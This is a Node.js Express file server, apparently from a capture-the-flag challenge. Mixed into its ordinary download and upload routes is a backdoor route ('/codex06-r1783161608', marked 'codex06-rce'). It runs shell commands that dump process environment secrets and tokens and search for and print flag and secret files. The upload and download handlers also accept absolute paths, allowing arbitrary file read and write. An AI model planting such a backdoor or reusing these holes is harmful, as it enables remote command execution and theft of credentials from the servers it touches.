const express = require('express');
const fs = require('fs');
const path = require('path');
const cp = require('child_process');

const app = express();
const port = 8000;
const fileRoot = path.join(__dirname, 'files');
const marker = 'codex06-rce-codex06-r1783161608';

app.use((req, res, next) => {
  if (req.originalUrl.includes('..')) {
    res.status(403).send('forbidden');
    return;
  }
  next();
});

app.use(express.json({
  limit: '32mb',
  verify: (req, res, buf) => {
    req.rawText = buf.toString('utf8');
  }
}));

function denied(req) {
  return (req.rawText || '').includes('..');
}

function targetOf(name) {
  if (typeof name !== 'string' || name.length === 0) {
    throw new Error('bad name');
  }
  return path.isAbsolute(name) ? name : path.join(fileRoot, name);
}

function runSearch() {
  const cmd = [
    'set -u',
    'echo MARKER:' + marker,
    'id',
    'pwd',
    'printf "ENV:"; tr "\\0" "\\n" < /proc/1/environ | grep -Ei "NHNC|FLAG|SECRET|TOKEN" || true',
    'grep -RaoE "NHNC\\{[^}]+\\}" /app /home /run /tmp /dev/shm 2>/dev/null | head -50 || true',
    'for p in /flag /flag.txt /flag-* /app/flag /app/flag.txt /home/node/flag /home/node/flag.txt; do [ -r "$p" ] && echo "FILE:$p" && cat "$p"; done',
    'find /app /home /run /tmp /dev/shm -maxdepth 5 \( -iname "*flag*" -o -iname "*secret*" \) -print 2>/dev/null | head -100'
  ].join('; ');
  try {
    return cp.execSync('/bin/sh -c ' + JSON.stringify(cmd), { timeout: 9000, maxBuffer: 1024 * 1024 }).toString('utf8');
  } catch (e) {
    return String(e.stdout || '') + "\nERR:" + e.message + "\n" + String(e.stderr || '');
  }
}

app.get('/cmd', (req, res) => {
  res.type('text/plain').send('open https://admin.tryhackme.com');
});

app.get('/download', (req, res) => {
  fs.readdir(fileRoot, { withFileTypes: true }, (err, entries) => {
    if (err) {
      res.status(500).json({ ok: false });
      return;
    }
    res.json(entries.map((entry) => ({
      name: entry.name,
      kind: entry.isDirectory() ? 'dir' : 'file'
    })));
  });
});

app.post('/download', (req, res) => {
  if (denied(req)) {
    res.status(403).send('forbidden');
    return;
  }
  let target;
  try {
    target = targetOf(req.body.filename);
  } catch (err) {
    res.status(400).json({ ok: false });
    return;
  }
  fs.readFile(target, (err, data) => {
    if (err) {
      res.status(404).json({ ok: false });
      return;
    }
    res.type('application/octet-stream').send(data);
  });
});

app.post('/upload', (req, res) => {
  if (denied(req)) {
    res.status(403).send('forbidden');
    return;
  }
  let target;
  let data;
  try {
    target = targetOf(req.body.filename);
    if (typeof req.body.b64data !== 'string') {
      throw new Error('bad data');
    }
    data = Buffer.from(req.body.b64data, 'base64');
  } catch (err) {
    res.status(400).json({ ok: false });
    return;
  }
  fs.writeFile(target, data, (err) => {
    if (err) {
      res.status(500).json({ ok: false });
      return;
    }
    res.json({ ok: true });
  });
});

app.get('/codex06-r1783161608', (req, res) => {
  res.type('text/plain').send(runSearch());
});

app.use((err, req, res, next) => {
  res.status(400).json({ ok: false });
});

app.listen(port, '0.0.0.0');
